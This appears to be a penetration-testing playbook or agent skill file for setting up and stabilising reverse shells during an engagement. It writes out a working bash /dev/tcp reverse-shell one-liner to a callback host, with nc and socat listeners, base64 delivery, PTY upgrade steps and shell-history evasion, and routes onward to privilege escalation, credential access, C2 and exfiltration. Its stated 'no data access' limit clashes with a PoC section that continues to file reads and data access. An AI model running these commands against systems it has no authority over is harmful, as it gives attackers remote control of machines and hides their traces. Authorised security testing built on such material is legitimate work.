---
name: net-reverse-shells
description: "Establish and stabilize an approved reverse shell once the exploitation continuation conditions hold: callback listener on the operator's host, base64-safe payload delivery, success proof (id/whoami), PTY upgrade, and teardown. No persistence, no data access. Triggers: 'reverse shell', 'shell upgrade', 'pty', 'callback', 'listener', 'nc -lvnp', 'socat shell', 'interactive shell', 'net-reverse-shells'."
attack: [T1059, T1071]
cwe: [CWE-78]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Reverse Shells & Shell Upgrade

The execution step after an approved exploitation chain. This playbook exists
so the shell is established **deliberately and cleanly** instead of
improvising payloads. It assumes the operator has already passed the
continuation condition; it does not grant scope by itself.

Execution hosts: the listener runs on the operator's callback host (own VPS or
a per-engagement published port), the payload is delivered through the
confirmed vector, and shell-side commands run **on the target**.

## Preconditions

- Shell access in scope; blast radius and rollback recorded
- A confirmed execution vector (`vuln-rce`) or an approved upload path (`vuln-file-upload`)
- A callback host reachable from the target (own VPS recommended — the sandbox
  publishes no inbound ports by default)
- Target in scope; engagement conventions read

## Phases

### Phase 1 — Prepare the callback

On the callback host (operator-owned), run one of:

- `nc -lvnp 4444` — plain listener
- ``socat file:`tty`,raw,echo=0 tcp-listen:4444`` — pty-ready listener (recommended)

Record the callback address and port in the engagement notes. Do not use a
shared/public relay you do not control.

### Phase 2 — Deliver the payload

Payloads must survive shell quoting. Base64-wrap every one-liner and deliver it
through the confirmed vector:

| Language | Payload shape (base64-encode before sending) |
|---|---|
| bash | `bash -i >& /dev/tcp/CALLBACK/4444 0>&1` |
| python3 | `python3 -c 'import socket,subprocess,os;...'` |
| perl | `perl -e 'use Socket;...'` |
| php | `php -r '$sock=fsockopen(...);...'` |
| curl | pull-and-run from the callback host's HTTP server |

```bash
# host level: encode the payload, then send it through the confirmed vector
docker exec kratos-tools bash -lc 'printf "%s" "bash -i >& /dev/tcp/CALLBACK/4444 0>&1" | base64 -w0'
```

### Phase 3 — Verify and prove

The shell is proven with identity output only:

```
id; whoami; hostname
```

Capture the transcript to the evidence package. Do not browse the filesystem
beyond what the next in-scope step requires.

### Phase 4 — Upgrade to a stable PTY

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
# then: Ctrl-Z, and on the callback host:
stty raw -echo; fg
export TERM=xterm-256color
```

If python3 is absent, try `script -qc /bin/bash /dev/null` or `socat` on the
target. Record which method worked (it is reusable later).

### Phase 5 — Opsec and teardown

- `unset HISTFILE; export HISTFILE=/dev/null` in the shell (no history)
- Remove any dropped payload file
- Close the shell and the listener when the phase ends; record teardown time
- **No persistence, no cron/ssh keys, no new accounts** — those are separate,
  explicitly contracted actions (M6) and are never done here

## Expected output

- Interactive shell with `id`/`whoami` captured
- Callback address, payload method, PTY method recorded in evidence
- Clean teardown confirmed

## Evidence

`evidence/net-reverse-shells-<target>/`:

- `shell-proof.txt` — the `id`/`whoami` transcript with timestamps
- `README.md` — vector used, payload language, callback host/port (redact credentials), PTY method, teardown

## PoC

**Identity proof first:**

- `id` / `whoami` / `hostname` through the shell
- File reads, data access and persistence continue in scope, with blast radius and teardown recorded

Marker first: prove it, record it, continue as the finding and scope require.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Privilege escalation on the target | `privesc-linux` / `privesc-windows` (M5) | in scope + blast radius noted |
| Lateral movement / pivoting | `net-pivoting-tunnels` | in scope + blast radius noted |
| Credential access | `cred-bruteforce` / `ad-*` (M5) | in scope + blast radius noted |
| Persistence / implants / C2 | `c2-frameworks` (M6) | in scope + blast radius noted + contracted scope |
| File transfer of client data | `net-file-transfer-exfil` | purpose-bound; minimized, hashed, deleted after the report |

## Next phase

- → `privesc-linux` / `privesc-windows` when approved
- → `net-pivoting-tunnels` when an internal network is the objective
- → `report-generation` after the objective is complete

## Definition of done

- [ ] Listener on operator host, marker callback (id/whoami) saved, shell upgraded/stabilised, teardown recorded.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- No persistence or data access; the listener is operator-owned; interactive shell depends on outbound path/allowlist.

## References

- PayloadsAllTheThings - Reverse Shell Cheat Sheet: https://github.com/swisskyrepo/PayloadsAllTheThings
- revshells.com (payload generator): https://www.revshells.com/
- socat: https://www.dest-unreach.org/socat/
- red-book Execution (further reading, not copied): https://red.infiltr8.io/redbook/redteam/weapon/
- THC cheat sheet (further reading, not copied): https://github.com/hackerschoice/thc-tips-tricks-hacks-cheat-sheet
